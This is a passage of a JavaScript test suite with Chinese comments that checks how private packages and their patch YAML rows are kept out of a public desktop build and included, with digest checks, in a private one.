      '@deepseek-ai/cordis': '^4.0.1',
    })
    assert.deepEqual(kept, { '@corum/corum-ide-ui': 'workspace:*', '@deepseek-ai/cordis': '^4.0.1' })
    // 空/未定义也安全（deployRoot 可能没有 dependencies）
    assert.deepEqual(withoutPrivatePackages(undefined), {})
  })
})

describe('patch 分层：A 线无行、B 线的四行只在一处定义', () => {
  const desktopPatch = readFileSync(join(DESKTOP_ROOT, 'cordis.patch.yml'), 'utf8')
  const idePatch = readFileSync(join(DESKTOP_ROOT, 'cordis.ide.patch.yml'), 'utf8')
  const privatePatchPath = join(DESKTOP_ROOT, PRIVATE_PATCH_FILENAME)
  const privatePatch = existsSync(privatePatchPath) ? readFileSync(privatePatchPath, 'utf8') : undefined

  /** 一份 patch 文本里某行 id 的顶层 insert 行（4 空格缩进的那条）。 */
  function insertRowCount(text, id) {
    return text.split('\n').filter((line) => new RegExp(`^\\s{4}-\\s*id:\\s*'?${id}'?\\s*$`).test(line)).length
  }

  it('公开默认的两份 yml 里不再有这四个包的行（否则 A 线会报找不到包）', () => {
    // 判据按**装载行**（`- id: X` / `name: 'X'`）而不是「文本里出现过这个名字」：
    // 两份 yml 里都留了指向 cordis.private.patch.yml 的注释，注释必然会点到包名。
    const rows = [
      ['corum-account', '@corum/corum-account'],
      ['corum-ui-account', '@corum/corum-ui-account'],
      ['ide-plugin-manager', '@corum/corum-ide-plugin-manager-ui'],
      ['ide-integrations', '@corum/corum-ide-integrations-ui'],
    ]
    for (const [file, text] of [['cordis.patch.yml', desktopPatch], ['cordis.ide.patch.yml', idePatch]]) {
      for (const [id, name] of rows) {
        assert.equal(insertRowCount(text, id), 0, `${file} 里仍有 ${id} 的装载行`)
        assert.equal(
          text.split('\n').some((line) => line.trim() === `name: '${name}'`),
          false,
          `${file} 里仍有 ${name} 的 name 行`,
        )
      }
    }
  })

  it('两份 yml 都留了指向 cordis.private.patch.yml 的注释（后来者不会再加回去）', () => {
    assert.match(desktopPatch, /cordis\.private\.patch\.yml/)
    assert.match(idePatch, /cordis\.private\.patch\.yml/)
  })

  it('cordis.private.patch.yml 存在，且四个行 id 各恰好一条、各在自己的 insert 块里', () => {
    assert.ok(privatePatch !== undefined, `${PRIVATE_PATCH_FILENAME} 必须存在（B 线的唯一行定义）`)
    const rows = [
      ['corum-account', '@corum/corum-account'],
      ['corum-ui-account', '@corum/corum-ui-account'],
      ['ide-plugin-manager', '@corum/corum-ide-plugin-manager-ui'],
      ['ide-integrations', '@corum/corum-ide-integrations-ui'],
    ]
    for (const [id, name] of rows) {
      assert.equal(insertRowCount(privatePatch, id), 1, `${id} 行应恰好一条`)
      // name 必须紧跟该行（缩进 6 空格）
      const lines = privatePatch.split('\n')
      const index = lines.findIndex((line) => new RegExp(`^\\s{4}-\\s*id:\\s*${id}\\s*$`).test(line))
      assert.ok(index >= 0)
      assert.equal(lines[index + 1].trim(), `name: '${name}'`)
    }
    // 只允许一个顶层 insert 块（行定义集中在同一块，publishRuntimeBundle 才原样搬走）
    const blocks = privatePatch.split('\n').filter((line) => /^- insert:\s*$/.test(line))
    assert.equal(blocks.length, 1, '顶层 `- insert:` 只允许一处')
    // 不允许混进覆盖行（disabled/config 必须留在 overlay 层）
    assert.equal(/^- id:/.test(privatePatch), false, '覆盖行不属于这一层')
  })
})

describe('boot：private patch 只在文件存在时进 patch 层栈', () => {
  const bootSource = readFileSync(join(DESKTOP_ROOT, 'src', 'host', 'boot.ts'), 'utf8')

  it('boot.ts 定义了 PRIVATE_PATCH 且来源是 PACKAGE_ROOT', () => {
    assert.match(bootSource, /const PRIVATE_PATCH = join\(PACKAGE_ROOT, 'cordis\.private\.patch\.yml'\)/)
  })

  it('layers.patchFiles 里是「存在才追加」，不是无条件加（A 线缺文件时不能抛）', () => {
    const layersStart = bootSource.indexOf('layers: {')
    assert.ok(layersStart > 0, '找不到 publishRuntimeBundle 的 layers 段')
    const layersBlock = bootSource.slice(layersStart, layersStart + 800)
    assert.match(
      layersBlock,
      /existsSync\(PRIVATE_PATCH\)\s*\?\s*\[PRIVATE_PATCH\]\s*:\s*\[\]/,
      'patchFiles 里必须用 existsSync(PRIVATE_PATCH) ? [PRIVATE_PATCH] : []',
    )
    assert.match(layersBlock, /DESKTOP_PATCH/)
  })

  it('没有对 disabled 行做过滤（红线 5：过滤 disabled 会让官方包复活撞服务名）', () => {
    assert.equal(/patchFiles\.filter\(/.test(bootSource), false)
    assert.equal(/\.filter\([^)]*disabled/.test(bootSource), false)
  })
})

describe('运行期 bundle：B 线才有的四行会被真的搬进 bundle', () => {
  it('publishRuntimeBundle 从真实的 cordis.private.patch.yml 搬出四条 insert 行', async () => {
    const { publishRuntimeBundle } = await import('../src/host/runtime-bundle.ts')
    const home = tempDir('corum-private-home-')
    const result = publishRuntimeBundle({
      home,
      profileDir: makeProfile(home),
      version: '0.0.0-test',
      layers: { patchFiles: [join(DESKTOP_ROOT, PRIVATE_PATCH_FILENAME)] },
    })
    assert.equal(result.rows, 4, `应搬出 4 条 insert 行，实际 ${result.rows}`)
    const bundlePatch = readFileSync(join(home, 'desktop-runtime-bundle', 'cordis.patch.yml'), 'utf8')
    for (const entry of EXPECTED_PRIVATE_PACKAGES) {
      assert.ok(bundlePatch.includes(entry.name), `bundle 里缺 ${entry.name} 那一行`)
    }
    assert.equal(bundlePatch.split('\n').filter((line) => /^- insert:\s*$/.test(line)).length, 1)
  })

  it('A 线（不传该文件）时 bundle 里不含任何私有包行', async () => {
    const { publishRuntimeBundle } = await import('../src/host/runtime-bundle.ts')
    const home = tempDir('corum-private-home-a-')
    const result = publishRuntimeBundle({
      home,
      profileDir: makeProfile(home),
      version: '0.0.0-test',
      layers: { patchFiles: [] },
    })
    assert.equal(result.rows, 0)
    const bundlePatch = readFileSync(join(home, 'desktop-runtime-bundle', 'cordis.patch.yml'), 'utf8')
    for (const entry of EXPECTED_PRIVATE_PACKAGES) assert.equal(bundlePatch.includes(entry.name), false)
  })
})

describe('出包前布局断言：A 线一个不许有、B 线四个必须齐且可对账', () => {
  /** 造一套「已落盘的 host 布局」：node_modules + 台账 + patch（B 线用）。 */
  function stagedHostLayout() {
    const hostRoot = tempDir('corum-private-host-')
    const hostNodeModules = join(hostRoot, 'node_modules')
    mkdirSync(hostNodeModules, { recursive: true })
    const { dir } = makePrivateTarballDir()
    const packages = compilePrivatePackages({
      dir,
      stagingRoot: join(tempDir('corum-private-staging-'), 'staging'),
      hostNodeModules: makeHostClosure(),
      satisfies: looseSatisfies,
    })
    const installed = installPrivatePackages({ packages, hostNodeModules })
    writeFileSync(join(hostRoot, 'private-packages.json'), `${JSON.stringify({ packages: installed }, null, 2)}\n`)
    writeFileSync(join(hostRoot, PRIVATE_PATCH_FILENAME), readFileSync(join(DESKTOP_ROOT, PRIVATE_PATCH_FILENAME), 'utf8'))
    return { hostRoot, hostNodeModules, installed }
  }

  it('A 线：干净布局通过并返回空（build 目录里没有四个包）', () => {
    const hostRoot = tempDir('corum-private-a-')
    const hostNodeModules = join(hostRoot, 'node_modules')
    mkdirSync(hostNodeModules, { recursive: true })
    assert.deepEqual(
      assertPrivatePackageLayout({ enabled: false, hostRoot, hostNodeModules }),
      [],
    )
  })

  it('A 线：闭包里混进私有包 / 有台账 / 有 patch 文件 ⇒ 三项全报', () => {
    const { hostRoot, hostNodeModules } = stagedHostLayout()
    let message = ''
    try {
      assertPrivatePackageLayout({ enabled: false, hostRoot, hostNodeModules })
    } catch (error) {
      message = error.message
    }
    assert.match(message, /A 线（公开默认构建）的出包前布局断言未通过/)
    assert.match(message, /@corum\/corum-account/)
    assert.match(message, /台账/)
    assert.match(message, new RegExp(PRIVATE_PATCH_FILENAME.replace(/\./g, '\\.')))
  })

  it('B 线：台账 + 四个包 + patch ⇒ 通过并返回四条可对账记录', () => {
    const { hostRoot, hostNodeModules } = stagedHostLayout()
    const verified = assertPrivatePackageLayout({ enabled: true, hostRoot, hostNodeModules })
    assert.deepEqual(verified.map((record) => record.name), FOUR_NAMES)
    assert.ok(verified.every((record) => /^[0-9a-f]{64}$/.test(record.digest)))
    assert.ok(verified.every((record) => /^[0-9a-f]{64}$/.test(record.tarballSha256)))
  })

  it('B 线：缺台账 / patch 里缺行 / 产物被改动（摘要不符）⇒ 全部 fail', () => {
    // 缺台账
    const noRecord = stagedHostLayout()
    rmSync(join(noRecord.hostRoot, 'private-packages.json'))
    assert.throws(
      () => assertPrivatePackageLayout({ enabled: true, ...noRecord }),
      /缺私有包台账/,
    )
    // patch 里少一行
    const missingRow = stagedHostLayout()
    writeFileSync(join(missingRow.hostRoot, PRIVATE_PATCH_FILENAME), "- insert:\n    - id: corum-account\n      name: '@corum/corum-account'\n")
    assert.throws(
      () => assertPrivatePackageLayout({ enabled: true, ...missingRow }),
      /没有 @corum\/corum-ui-account 的装载行|布局断言未通过/,
    )
    // 产物被改动
    const tampered = stagedHostLayout()
    writeFileSync(join(tampered.hostNodeModules, '@corum', 'corum-account', 'lib', 'index.js'), 'tampered\n')
    assert.throws(
      () => assertPrivatePackageLayout({ enabled: true, ...tampered }),
      /摘要与台账不符/,
    )
  })
})

describe('探针面自检（防止判据因为路径写错而永绿）', () => {
  it('本测试依赖的真实文件都在', () => {
    for (const relative of ['cordis.patch.yml', 'cordis.ide.patch.yml', PRIVATE_PATCH_FILENAME, 'src/host/boot.ts']) {
      assert.ok(statSync(join(DESKTOP_ROOT, relative)).isFile(), `缺 ${relative}`)
    }
  })
})
